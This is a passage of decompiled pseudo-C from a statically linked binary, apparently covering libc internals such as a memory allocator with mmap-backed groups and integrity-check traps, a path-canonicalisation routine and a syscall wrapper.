    return -1;
  }
  uVar12 = *(ulong *)(&DAT_004163b0 + uVar24 * 8);
  uVar25 = (ulong)uVar1 * 0x10;
  if ((int)param_1 < 9) {
    lVar23 = uVar24 * 3;
    uVar7 = (uint)(byte)(&DAT_00413d90)[lVar23];
    if ((uVar12 < (ulong)(long)(int)((uint)(byte)(&DAT_00413d90)[lVar23] * 4)) &&
       (uVar7 = (uint)(byte)(&DAT_00413d91)[lVar23],
       uVar12 < (ulong)(long)(int)((uint)(byte)(&DAT_00413d91)[lVar23] * 4))) {
      uVar7 = (uint)(byte)(&DAT_00413d92)[lVar23];
    }
LAB_004038a6:
    lVar23 = (long)(int)uVar7;
    if (uVar7 != 1) goto LAB_004038b3;
LAB_00403b80:
    if (uVar25 + 0x10 < 0x801) {
      lVar23 = 2;
      uVar7 = 2;
      goto LAB_004038b3;
    }
    uVar16 = 4;
    uVar18 = uVar25;
  }
  else {
    uVar7 = (uint)(byte)(&DAT_00413d80)[param_1 & 3];
    if (((&DAT_00413d80)[param_1 & 3] & 1) == 0) {
      do {
        if ((ulong)(long)(int)(uVar7 * 4) <= uVar12) {
          lVar23 = (long)(int)uVar7;
          if (lVar23 * uVar25 < 0x100000) goto LAB_004038b3;
          goto LAB_00403b60;
        }
        uVar7 = (int)uVar7 >> 1;
      } while ((uVar7 & 1) == 0);
    }
    if ((long)(int)uVar7 * uVar25 < 0x100000) goto LAB_004038a6;
LAB_00403b60:
    do {
      uVar7 = (int)uVar7 >> 1;
    } while (0xfffff < (long)(int)uVar7 * uVar25);
    lVar23 = (long)(int)uVar7;
    if (uVar7 == 1) goto LAB_00403b80;
LAB_004038b3:
    uVar18 = uVar25 * lVar23;
    if (uVar18 + 0x10 < 0x801) {
      uVar12 = uVar18 >> 4;
      if (0x90 < uVar18) {
        uVar12 = uVar12 + 1;
        uVar17 = (uint)(uVar12 >> 2) | (uint)(uVar12 >> 1);
        uVar17 = uVar17 | uVar17 >> 2;
        uVar17 = uVar17 | uVar17 >> 4;
        iVar21 = (char)(&DAT_00413d60)[(~uVar17 & uVar17 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar10 = iVar21 + -4;
        if (*(ushort *)(&DAT_00413dc0 + (long)(iVar21 + -3) * 2) < uVar12) {
          iVar10 = iVar21 + -2;
        }
        uVar12 = (ulong)(iVar10 + (uint)(*(ushort *)(&DAT_00413dc0 + (long)iVar10 * 2) < uVar12));
      }
      uVar17 = FUN_004036a0(uVar12,uVar18 + 0xc);
      if (-1 < (int)uVar17) {
        lVar3 = *(long *)(&DAT_00416230 + (long)(int)uVar12 * 8);
        iVar21 = (uint)*(ushort *)(&DAT_00413dc0 + (long)(int)uVar12 * 2) * 0x10 + -4;
        if (((*(byte *)(lVar3 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar3 + 0x20))) {
          lVar14 = (*(ulong *)(lVar3 + 0x20) & 0xfffffffffffff000) - 0x10;
        }
        else {
          lVar14 = (long)(int)((uint)*(ushort *)
                                      (&DAT_00413dc0 +
                                      (ulong)(*(ushort *)(lVar3 + 0x20) >> 6 & 0x3f) * 2) << 4);
        }
        uVar12 = (lVar14 - iVar21) - 4;
        uVar18 = uVar12 >> 4;
        puVar13 = (undefined8 *)(*(long *)(lVar3 + 0x10) + 0x10 + (int)uVar17 * lVar14);
        lVar14 = (long)puVar13 + lVar14 + -4;
        if (*(char *)((long)puVar13 + -3) == '\0') {
          bVar22 = (byte)DAT_004161ec;
        }
        else {
          bVar22 = (char)*(undefined2 *)((long)puVar13 + -2) + 1;
        }
        uVar9 = (uint)bVar22;
        if (*(char *)((long)puVar13 + -4) != '\0') {
          do {
          } while( true );
        }
        if (((uVar18 < (ulong)(long)(int)uVar9) &&
            (uVar12 = uVar12 >> 5 | uVar18, uVar12 = uVar12 | uVar12 >> 2,
            uVar9 = uVar9 & ((uint)uVar12 | (uint)(uVar12 >> 4)), uVar18 < (ulong)(long)(int)uVar9))
           && (uVar9 = (uVar9 - (int)uVar18) - 1, uVar18 < (ulong)(long)(int)uVar9)) {
          do {
          } while( true );
        }
        if (uVar9 != 0) {
          *(short *)((long)puVar13 + -2) = (short)uVar9;
          *(undefined1 *)((long)puVar13 + -3) = 0xe0;
          puVar13 = (undefined8 *)((long)puVar13 + (long)(int)(uVar9 << 4));
          *(undefined1 *)((long)puVar13 + -4) = 0;
        }
        lVar3 = *(long *)(lVar3 + 0x10);
        *(char *)((long)puVar13 + -3) = (char)uVar17;
        *(short *)((long)puVar13 + -2) = (short)((ulong)((long)puVar13 + (-0x10 - lVar3)) >> 4);
        cVar15 = '\0';
        iVar21 = ((int)lVar14 - (int)puVar13) - iVar21;
        if (iVar21 != 0) {
          *(undefined1 *)(lVar14 + -iVar21) = 0;
          if (iVar21 < 5) {
            uVar17 = (uint)*(byte *)((long)puVar13 + -3);
            cVar15 = (char)iVar21 * ' ';
          }
          else {
            cVar15 = -0x60;
            *(int *)(lVar14 + -4) = iVar21;
            *(undefined1 *)(lVar14 + -5) = 0;
            uVar17 = (uint)*(byte *)((long)puVar13 + -3);
          }
        }
        puVar19 = (undefined1 *)((long)puVar13 + 0xc);
        *(byte *)((long)puVar13 + -3) = ((byte)uVar17 & 0x1f) + cVar15;
        *(ulong *)pauVar11[2] = *(ulong *)pauVar11[2] & 0xfff;
        *(byte *)((long)puVar13 + -3) = *(byte *)((long)puVar13 + -3) & 0x1f | 0xc0;
        iVar21 = 0;
        do {
          iVar21 = iVar21 + 1;
          *puVar19 = 0;
          puVar19 = puVar19 + uVar25;
        } while (iVar21 <= (int)uVar7);
        iVar10 = uVar7 - 1;
        iVar21 = iVar10;
        goto LAB_00403a2c;
      }
      *(undefined8 *)pauVar11[2] = 0;
      *pauVar11 = (undefined1  [16])0x0;
      pauVar11[1] = (undefined1  [16])0x0;
      if (DAT_004161f0 == (undefined1 (*) [16])0x0) {
        *(undefined1 (**) [16])*pauVar11 = pauVar11;
        *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
        DAT_004161f0 = pauVar11;
        return -1;
      }
      goto LAB_00403fa3;
    }
    uVar16 = (ulong)(int)(uVar7 * 4);
  }
  uVar17 = param_1 - 7;
  if (uVar17 < 0x20) {
    bVar22 = (&DAT_00416550)[(int)uVar17];
    bVar4 = 99 < bVar22;
    bVar5 = bVar22 < 100;
    if (((&DAT_00416530)[(int)uVar17] != 0) &&
       ((int)((uint)DAT_00416570 - (uint)(byte)(&DAT_00416530)[(int)uVar17]) < 10)) {
      cVar15 = -0x6a;
      if (bVar22 < 99) {
        cVar15 = bVar22 + 1;
      }
      (&DAT_00416550)[(int)uVar17] = cVar15;
    }
  }
  else {
    bVar5 = true;
    bVar4 = false;
  }
  bVar22 = DAT_00416570 + 1;
  if (DAT_00416570 == 0xff) {
    bVar22 = 1;
    _DAT_00416530 = (undefined1  [16])0x0;
    _DAT_00416540 = (undefined1  [16])0x0;
  }
  if ((uVar24 & 1) == 0) {
    if ((int)param_1 < 0x20) {
      uVar12 = uVar12 + *(long *)(&DAT_004163b0 + (long)(int)(param_1 + 1) * 8);
      if (uVar16 <= uVar12) goto LAB_00403948;
LAB_0040393f:
      if (!bVar5) goto LAB_00403948;
      if ((param_1 & 3) == 2) {
        if (0x4000 < uVar18) goto LAB_004040e3;
        goto LAB_00403948;
      }
      if (uVar18 < 0x8001) {
        if (uVar18 < 0x2001) goto LAB_00403948;
        bVar5 = true;
        lVar23 = 5;
        uVar7 = 5;
      }
      else {
LAB_004040e3:
        bVar5 = true;
        lVar23 = 3;
        uVar7 = 3;
      }
    }
    else {
      if (uVar12 < uVar16) goto LAB_0040393f;
LAB_00403948:
      lVar23 = (long)(int)uVar7;
      bVar5 = uVar7 < 8;
    }
    uVar18 = lVar23 * uVar25 + 0x10 + (ulong)(-(int)(lVar23 * uVar25) - 0x10U & 0xfff);
    if ((!bVar4) && (bVar5)) goto LAB_00403973;
  }
  else {
    if (((uVar16 <= uVar12) || (!bVar5)) || (((param_1 & 3) != 1 || (uVar18 < 0x8001))))
    goto LAB_00403948;
    lVar23 = (ulong)uVar1 * 0x20;
    uVar7 = 2;
    uVar18 = lVar23 + 0x10 + (ulong)(-(int)lVar23 - 0x10U & 0xfff);
LAB_00403973:
    uVar16 = (ulong)(-(int)param_2 - 0x14U & 0xfff) + 0x14 + param_2;
    if (uVar16 < uVar25 + 0x10) {
      uVar7 = 1;
      uVar18 = uVar16;
    }
    else if ((0x3fff < uVar16) && (uVar12 < (ulong)(long)(int)(uVar7 * 2))) {
      uVar7 = 1;
      uVar18 = uVar16;
    }
  }
  DAT_00416570 = bVar22;
  puVar13 = (undefined8 *)FUN_00404e80(0,uVar18,3,0x22,0xffffffff,0);
  if (puVar13 != (undefined8 *)0xffffffffffffffff) {
    lVar23 = (long)(int)uVar7;
    auVar6._8_8_ = 0;
    auVar6._0_8_ = uVar25;
    *(ulong *)pauVar11[2] =
         uVar18 & 0xfffffffffffff000 | (ulong)((uint)*(undefined8 *)pauVar11[2] & 0xfff);
    iVar21 = uVar7 - 1;
    DAT_004161ec = DAT_004161ec + 1;
    iVar8 = SUB164((ZEXT816(0) << 0x40 | ZEXT816(0xff0)) / auVar6,0) + -1;
    if ((int)uVar7 <= iVar8) {
      iVar8 = iVar21;
    }
    iVar10 = 0;
    if (-1 < iVar8) {
      iVar10 = iVar8;
    }
LAB_00403a2c:
    *(long *)(&DAT_004163b0 + uVar24 * 8) = *(long *)(&DAT_004163b0 + uVar24 * 8) + lVar23;
    *(undefined8 **)pauVar11[1] = puVar13;
    *(int *)(pauVar11[1] + 8) = (2 << ((byte)iVar10 & 0x1f)) + -1;
    *(int *)(pauVar11[1] + 0xc) = ((2 << ((byte)iVar21 & 0x1f)) - *(int *)(pauVar11[1] + 8)) + -1;
    *puVar13 = pauVar11;
    *(byte *)(*(long *)pauVar11[1] + 8) =
         (byte)iVar10 & 0x1f | *(byte *)(*(long *)pauVar11[1] + 8) & 0xe0;
    iVar21 = *(int *)(pauVar11[1] + 8);
    *(ushort *)pauVar11[2] =
         (short)uVar7 - 1U & 0x1f | 0x20 | (ushort)((param_1 & 0x3f) << 6) |
         *(ushort *)pauVar11[2] & 0xf000;
    *(int *)(pauVar11[1] + 8) = iVar21 + -1;
    if (*(long *)(*pauVar11 + 8) != 0) {
      do {
      } while( true );
    }
    if (*(long *)*pauVar11 == 0) {
      plVar2 = (long *)(&DAT_004161e0)[uVar24 + 10];
      if (plVar2 == (long *)0x0) {
        *(undefined1 (**) [16])*pauVar11 = pauVar11;
        *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
        (&DAT_004161e0)[uVar24 + 10] = pauVar11;
      }
      else {
        *(long **)(*pauVar11 + 8) = plVar2;
        lVar23 = *plVar2;
        *(long *)*pauVar11 = lVar23;
        *(undefined1 (**) [16])(lVar23 + 8) = pauVar11;
        **(undefined8 **)(*pauVar11 + 8) = pauVar11;
      }
      return 0;
    }
    do {
    } while( true );
  }
  *(undefined8 *)pauVar11[2] = 0;
  *pauVar11 = (undefined1  [16])0x0;
  pauVar11[1] = (undefined1  [16])0x0;
  if (DAT_004161f0 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*pauVar11 = pauVar11;
    *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
    DAT_004161f0 = pauVar11;
    return -1;
  }
LAB_00403fa3:
  plVar2 = (long *)DAT_004161f0;
  *(undefined1 (**) [16])(*pauVar11 + 8) = DAT_004161f0;
  lVar23 = *plVar2;
  *(long *)*pauVar11 = lVar23;
  *(undefined1 (**) [16])(lVar23 + 8) = pauVar11;
  **(undefined8 **)(*pauVar11 + 8) = pauVar11;
  return -1;
}

// ---- FUN_00404190 @ 00404190 ----
long FUN_00404190(ulong param_1)

{
  uint uVar1;
  ulong uVar2;
  long *plVar3;
  long lVar4;
  undefined4 *puVar5;
  byte bVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  long lVar10;
  ulong uVar11;
  char cVar12;
  ulong uVar13;
  long lVar14;
  bool bVar15;
  
  if (0x7fffffffffffeffe < param_1) {
    puVar5 = (undefined4 *)FUN_00402840();
    *puVar5 = 0xc;
    return 0;
  }
  if (0x1ffeb < param_1) {
    plVar3 = (long *)FUN_00404e80(0,param_1 + 0x14,3,0x22,0xffffffff,0);
    if (plVar3 == (long *)0xffffffffffffffff) {
      return 0;
    }
    if (DAT_00416163 != '\0') {
      FUN_0040e340(&DAT_00416580);
    }
    bVar15 = DAT_00416570 == -1;
    DAT_00416570 = DAT_00416570 + '\x01';
    if (bVar15) {
      DAT_00416570 = '\x01';
      _DAT_00416530 = (undefined1  [16])0x0;
      _DAT_00416540 = (undefined1  [16])0x0;
    }
    lVar4 = FUN_00403300();
    if (lVar4 == 0) {
      FUN_0040e420(&DAT_00416580);
      FUN_00404f90(plVar3,param_1 + 0x14);
      return 0;
    }
    *(long **)(lVar4 + 0x10) = plVar3;
    bVar6 = 0;
    lVar14 = 0;
    *plVar3 = lVar4;
    *(undefined4 *)(lVar4 + 0x1c) = 0;
    *(undefined4 *)(lVar4 + 0x18) = 0;
    *(ulong *)(lVar4 + 0x20) = param_1 + 0x1013 & 0xfffffffffffff000 | 0xfe0;
    uVar1 = DAT_004161ec + 1;
    DAT_004161ec = uVar1;
    goto LAB_0040444b;
  }
  uVar2 = param_1 + 3 >> 4;
  uVar11 = (ulong)(int)uVar2;
  uVar13 = uVar11;
  if (0x9f < param_1 + 3) {
    uVar2 = uVar2 + 1;
    uVar1 = (uint)(uVar2 >> 2) & 0x3fffffff | (uint)(uVar2 >> 1) & 0x7fffffff;
    uVar1 = uVar1 | uVar1 >> 2;
    uVar1 = uVar1 | uVar1 >> 4;
    uVar1 = uVar1 | uVar1 >> 8;
    iVar9 = (char)(&DAT_00413d60)[(~uVar1 & uVar1 + 1) * 0x76be629 >> 0x1b] * 4;
    uVar1 = iVar9 - 4;
    if (*(ushort *)(&DAT_00413dc0 + (long)(iVar9 + -3) * 2) < uVar2) {
      uVar1 = iVar9 - 2;
    }
    uVar7 = uVar1;
    if (*(ushort *)(&DAT_00413dc0 + (long)(int)uVar1 * 2) < uVar2) {
      uVar7 = uVar1 + 1;
    }
    uVar11 = (ulong)uVar7;
    uVar13 = (long)(int)uVar1;
    if (*(ushort *)(&DAT_00413dc0 + (long)(int)uVar1 * 2) < uVar2) {
      uVar13 = (long)(int)uVar7;
    }
  }
  if (DAT_00416163 != '\0') {
    FUN_0040e340(&DAT_00416580);
    uVar11 = uVar11 & 0xffffffff;
  }
  uVar1 = DAT_004161ec;
  lVar4 = *(long *)(&DAT_00416230 + uVar13 * 8);
  if (lVar4 == 0) {
    uVar7 = (uint)uVar11;
    if ((((3 < (int)uVar7) && ((int)uVar7 < 0x20)) && (uVar7 != 6)) &&
       (((uVar11 & 1) == 0 && (*(long *)(&DAT_004163b0 + uVar13 * 8) == 0)))) {
      uVar7 = uVar7 | 1;
      lVar4 = *(long *)(&DAT_00416230 + (long)(int)uVar7 * 8);
      uVar2 = *(ulong *)(&DAT_004163b0 + (long)(int)uVar7 * 8);
      if (lVar4 == 0) {
        uVar11 = uVar11 & 0xffffffff;
        if (uVar2 + 3 < 0xd) {
          uVar11 = (ulong)uVar7;
        }
      }
      else {
        if ((*(int *)(lVar4 + 0x18) == 0) && (*(int *)(lVar4 + 0x1c) == 0)) {
          uVar2 = uVar2 + 3;
        }
        if (uVar2 < 0xd) {
          uVar11 = (ulong)uVar7;
          goto LAB_00404300;
        }
      }
    }
  }
  else {
LAB_00404300:
    uVar7 = *(uint *)(lVar4 + 0x18);
    uVar8 = -uVar7 & uVar7;
    if (uVar8 != 0) {
      *(uint *)(lVar4 + 0x18) = uVar7 - uVar8;
      bVar6 = (&DAT_00413d60)[(-uVar8 & uVar8) * 0x76be629 >> 0x1b];
      lVar14 = (long)(char)bVar6;
      goto LAB_0040444b;
    }
  }
  iVar9 = FUN_004036a0(uVar11 & 0xffffffff,param_1);
  bVar6 = (byte)iVar9;
  if (iVar9 < 0) {
    FUN_0040e420(&DAT_00416580);
    return 0;
  }
  lVar4 = *(long *)(&DAT_00416230 + (long)(int)uVar11 * 8);
  lVar14 = (long)iVar9;
  uVar1 = DAT_004161ec;
LAB_0040444b:
  FUN_0040e420(&DAT_00416580);
  if (((*(byte *)(lVar4 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
    lVar10 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar10 = (long)(int)((uint)*(ushort *)
                                (&DAT_00413dc0 + (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2)
                        << 4);
  }
  uVar2 = (lVar10 - param_1) - 4;
  lVar14 = *(long *)(lVar4 + 0x10) + 0x10 + lVar14 * lVar10;
  uVar13 = uVar2 >> 4;
  lVar10 = lVar14 + -4 + lVar10;
  uVar1 = uVar1 & 0xff;
  if (*(char *)(lVar14 + -3) != '\0') {
    uVar1 = (uint)(byte)((char)*(undefined2 *)(lVar14 + -2) + 1);
  }
  if (*(char *)(lVar14 + -4) == '\0') {
    if (((uVar13 < (ulong)(long)(int)uVar1) &&
        (uVar2 = uVar2 >> 5 | uVar13, uVar2 = uVar2 | uVar2 >> 2,
        uVar1 = uVar1 & ((uint)uVar2 | (uint)(uVar2 >> 4)), uVar13 < (ulong)(long)(int)uVar1)) &&
       (uVar1 = (uVar1 - (int)uVar13) - 1, uVar13 < (ulong)(long)(int)uVar1)) {
      do {
      } while( true );
    }
    if (uVar1 != 0) {
      *(short *)(lVar14 + -2) = (short)uVar1;
      *(undefined1 *)(lVar14 + -3) = 0xe0;
      lVar14 = lVar14 + (int)(uVar1 << 4);
      *(undefined1 *)(lVar14 + -4) = 0;
    }
    lVar4 = *(long *)(lVar4 + 0x10);
    cVar12 = '\0';
    *(byte *)(lVar14 + -3) = bVar6;
    *(short *)(lVar14 + -2) = (short)((lVar14 - lVar4) - 0x10U >> 4);
    iVar9 = ((int)lVar10 - (int)lVar14) - (int)param_1;
    if (iVar9 != 0) {
      *(undefined1 *)(lVar10 + -iVar9) = 0;
      if (iVar9 < 5) {
        *(byte *)(lVar14 + -3) = (*(byte *)(lVar14 + -3) & 0x1f) + (char)iVar9 * ' ';
        return lVar14;
      }
      *(int *)(lVar10 + -4) = iVar9;
      cVar12 = -0x60;
      *(undefined1 *)(lVar10 + -5) = 0;
      bVar6 = *(byte *)(lVar14 + -3);
    }
    *(byte *)(lVar14 + -3) = (bVar6 & 0x1f) + cVar12;
    return lVar14;
  }
  do {
  } while( true );
}

// ---- FUN_00404650 @ 00404650 ----

bool FUN_00404650(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  int iVar3;
  ulong uVar4;
  long lVar5;
  uint uVar6;
  bool bVar7;
  
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar4 = (ulong)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar6 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar4 = (ulong)*(int *)(param_1 - 8);
    if (*(int *)(param_1 - 8) < 0x10000) {
      do {
      } while( true );
    }
  }
  iVar3 = (int)uVar4;
  lVar5 = param_1 - (long)(iVar3 << 4);
  uVar1 = *(ulong *)(lVar5 + -0x10);
  if (lVar5 + -0x10 != *(long *)(uVar1 + 0x10)) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar6 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar6 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != DAT_004161e0) {
    do {
    } while( true );
  }
  uVar6 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar6 < 0x30) {
    if (iVar3 < (int)(uVar2 * *(ushort *)(&DAT_00413dc0 + (ulong)uVar6 * 2))) {
      do {
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(&DAT_00413dc0 + (ulong)uVar6 * 2)) <= iVar3) {
LAB_00404722:
      do {
      } while( true );
    }
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) goto LAB_0040472d;
  }
  else {
    if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00404722;
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) {
      return true;
    }
  }
  if (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < uVar4) {
    do {
    } while( true );
  }
LAB_0040472d:
  uVar2 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if (0x2f < (byte)uVar2) {
    return true;
  }
  bVar7 = false;
  if (((*(byte *)(uVar1 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(uVar1 + 0x20))) {
    bVar7 = (*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) - 0x10 <
            (ulong)(long)(int)((uint)*(ushort *)(&DAT_00413dc0 + (ulong)uVar2 * 2) << 4);
  }
  return bVar7;
}

// ---- thunk_FUN_0040fa30 @ 004047f0 ----

void thunk_FUN_0040fa30(void)

{
  FUN_0040fa30();
  return;
}

// ---- FUN_00404800 @ 00404800 ----

undefined8 FUN_00404800(long param_1,long param_2)

{
  char *pcVar1;
  char cVar2;
  char cVar3;
  ulong uVar4;
  long lVar5;
  char *pcVar6;
  int *piVar7;
  undefined8 uVar8;
  undefined4 *puVar9;
  ulong uVar10;
  char *pcVar11;
  long lVar12;
  char *pcVar13;
  ulong uVar14;
  ulong uVar15;
  long in_FS_OFFSET;
  bool bVar16;
  ulong local_2070;
  long local_2058;
  undefined8 local_2050;
  char local_2048 [4094];
  char acStack_104a [4098];
  char acStack_48 [8];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == 0) {
    puVar9 = (undefined4 *)FUN_00402840();
    *puVar9 = 0x16;
  }
  else {
    uVar4 = FUN_0040dc20(param_1,0x1001);
    if (uVar4 != 0) {
      if (uVar4 < 0x1000) {
        uVar14 = 0;
        pcVar11 = (char *)(0x1000 - uVar4);
        pcVar1 = acStack_104a + 2;
        FUN_0040e220(pcVar1 + (long)pcVar11,param_1,uVar4 + 1);
        local_2050 = local_2048;
        cVar3 = '\0';
        local_2070 = 0;
        local_2058 = 0;
LAB_004048c1:
        uVar4 = local_2070;
        cVar2 = acStack_104a[(long)(pcVar11 + 2)];
        while (cVar2 != '/') {
          pcVar6 = pcVar1 + (long)pcVar11;
          lVar5 = FUN_0040d880(pcVar6,0x2f);
          lVar5 = lVar5 - (long)pcVar6;
          if ((lVar5 == 0) && (cVar3 == '\0')) {
            local_2048[uVar14] = '\0';
            if (local_2048[0] == '/') goto LAB_00404c8b;
            lVar5 = FUN_0040e770(pcVar1,0x1001);
            if (lVar5 == 0) goto LAB_00404a73;
            uVar10 = FUN_0040da80(pcVar1);
            uVar15 = uVar14;
            if (local_2070 == 0) goto LAB_00404d5b;
            local_2070 = 0;
            lVar5 = uVar4 - 1;
            goto LAB_00404d2c;
          }
          lVar12 = lVar5;
          uVar10 = uVar14;
          if (lVar5 == 1) {
            pcVar13 = pcVar11 + 1;
            if (acStack_104a[(long)(pcVar11 + 2)] == '.') goto LAB_00404a3c;
            if (uVar14 != 0) goto LAB_0040490a;
            uVar15 = 1;
            FUN_0040e220(local_2050,pcVar6,1);
            pcVar13 = pcVar11 + 1;
            local_2048[1] = 0;
            bVar16 = false;
          }
          else {
            if (uVar14 != 0) {
LAB_0040490a:
              if (local_2048[uVar14 - 1] != '/') {
                if (pcVar11 == (char *)0x0) goto LAB_00404a68;
                acStack_104a[(long)(pcVar11 + 1)] = '/';
                lVar12 = lVar5 + 1;
                pcVar11 = pcVar11 + -1;
              }
            }
            uVar15 = uVar14 + lVar12;
            if (0xfff < uVar15) goto LAB_00404a68;
            FUN_0040e220(local_2050 + uVar14,pcVar1 + (long)pcVar11);
            local_2048[uVar15] = '\0';
            pcVar13 = pcVar11 + lVar12;
            bVar16 = false;
            if (((lVar5 == 2) && (bVar16 = false, acStack_104a[(long)pcVar13] == '.')) &&
               (bVar16 = false, acStack_104a[(long)(pcVar13 + 1)] == '.')) {
              if (uVar14 <= local_2070 * 3) {
                local_2070 = local_2070 + 1;
                uVar14 = uVar15;
                goto LAB_00404a3c;
              }
              if (cVar3 == '\0') goto LAB_00404b7a;
              bVar16 = true;
            }
          }
          pcVar6 = (char *)FUN_0040e8a0(local_2050,pcVar1);
          if (pcVar13 == pcVar6) goto LAB_00404a68;
          if (pcVar6 == (char *)0x0) goto LAB_00404bf0;
          if ((long)pcVar6 < 0) {
            piVar7 = (int *)FUN_00402840();
            if (*piVar7 != 0x16) goto LAB_00404a73;
            if (bVar16) goto LAB_00404b7a;
            cVar3 = acStack_104a[(long)(pcVar13 + 2)];
            pcVar6 = pcVar1 + (long)pcVar13;
            if (lVar5 != 0) {
              uVar14 = uVar15;
            }
            cVar2 = *pcVar6;
            pcVar11 = pcVar13;
            goto joined_r0x00404b3d;
          }
          local_2058 = local_2058 + 1;
          if (local_2058 == 0x28) {
            puVar9 = (undefined4 *)FUN_00402840();
            *puVar9 = 0x28;
            goto LAB_00404a73;
          }
          if (acStack_104a[(long)(pcVar6 + 1)] == '/') {
            cVar2 = acStack_104a[(long)(pcVar13 + 2)];
            while (cVar2 == '/') {
              pcVar13 = pcVar13 + 1;
              cVar2 = pcVar1[(long)pcVar13];
            }
          }
          pcVar11 = pcVar13 + -(long)pcVar6;
          FUN_0040e252(pcVar1 + (long)pcVar11,pcVar1,pcVar6);
          cVar2 = acStack_104a[(long)(pcVar11 + 2)];
        }
        local_2048[0] = '/';
        pcVar13 = pcVar11 + 1;
        if ((acStack_104a[(long)(pcVar11 + 3)] == '/') && (acStack_104a[(long)(pcVar11 + 4)] != '/')
           ) {
          local_2048[1] = 0x2f;
          cVar3 = '\0';
          local_2070 = 0;
          uVar14 = 2;
        }
        else {
          cVar3 = '\0';
          local_2070 = 0;
          uVar14 = 1;
        }
        goto LAB_00404a3c;
      }
      goto LAB_00404a68;
    }
LAB_00404bf0:
    puVar9 = (undefined4 *)FUN_00402840();
    *puVar9 = 2;
  }
  goto LAB_00404a73;
  while (uVar10 = uVar14 - 1, local_2050[uVar14 - 1] != '/') {
LAB_00404b7a:
    uVar14 = uVar10;
    if (uVar14 == 0) goto LAB_00404b7f;
  }
  if (uVar14 == 1) {
LAB_00404b7f:
    cVar3 = '\0';
  }
  else if ((uVar14 != 2) || (cVar3 = '\0', local_2048[0] != '/')) {
    cVar3 = '\0';
    uVar14 = uVar14 - 1;
  }
LAB_00404a3c:
  pcVar6 = pcVar1 + (long)pcVar13;
  cVar2 = *pcVar6;
  pcVar11 = pcVar13;
joined_r0x00404b3d:
  pcVar13 = pcVar6;
  if (cVar2 == '/') {
    do {
      pcVar13 = pcVar13 + 1;
    } while (*pcVar13 == '/');
    pcVar11 = pcVar13 + ((long)pcVar11 - (long)pcVar6);
  }
  goto LAB_004048c1;
  while( true ) {
    uVar4 = local_2070 + 2;
    uVar15 = local_2070 + 3;
    local_2070 = uVar4;
    if (uVar4 < uVar14) {
      local_2070 = uVar15;
    }
    bVar16 = lVar5 == 0;
    lVar5 = lVar5 + -1;
    if (bVar16) break;
LAB_00404d2c:
    if (1 < uVar10) {
      lVar12 = uVar10 + 1;
      uVar10 = uVar10 - 1;
      if (acStack_104a[lVar12] != '/') goto LAB_00404d2c;
    }
  }
  uVar15 = uVar14 - local_2070;
LAB_00404d5b:
  if ((uVar14 != local_2070) && (acStack_104a[uVar10 + 1] != '/')) {
    acStack_104a[uVar10 + 2] = '/';
    uVar10 = uVar10 + 1;
  }
  if (uVar10 + uVar15 + 1 < 0x1000) {
    uVar14 = uVar10 + uVar15;
    FUN_0040e252(local_2048 + uVar10,local_2048 + local_2070);
    FUN_0040e220(local_2048,pcVar1,uVar10);
LAB_00404c8b:
    if (param_2 == 0) {
      uVar8 = FUN_0040da30(local_2048);
    }
    else {
      uVar8 = FUN_0040e220(param_2,local_2048,uVar14 + 1);
    }
    goto LAB_00404a75;
  }
LAB_00404a68:
  puVar9 = (undefined4 *)FUN_00402840();
  *puVar9 = 0x24;
LAB_00404a73:
  uVar8 = 0;
LAB_00404a75:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar8;
}

// ---- FUN_00404df0 @ 00404df0 ----

void FUN_00404df0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7)

{
  long lVar1;
  long in_FS_OFFSET;
  undefined1 local_38 [8];
  undefined8 local_30;
  undefined8 local_28;
  undefined8 local_20;
  undefined8 local_18;
  undefined8 local_10;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  syscall();
  local_30 = param_2;
  local_28 = param_3;
  local_20 = param_4;
  local_18 = param_5;
  local_10 = param_6;
  FUN_00402b60(param_1,param_3,param_4,local_38,param_6,param_7,8,&param_7,local_38);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00404e70 @ 00404e70 ----

void FUN_00404e70(void)

{
  return;
}

// ---- FUN_00404e80 @ 00404e80 ----
undefined8
FUN_00404e80(undefined8 param_1,ulong param_2,int param_3,uint param_4,undefined8 param_5,
            ulong param_6)

{
  undefined8 uVar1;
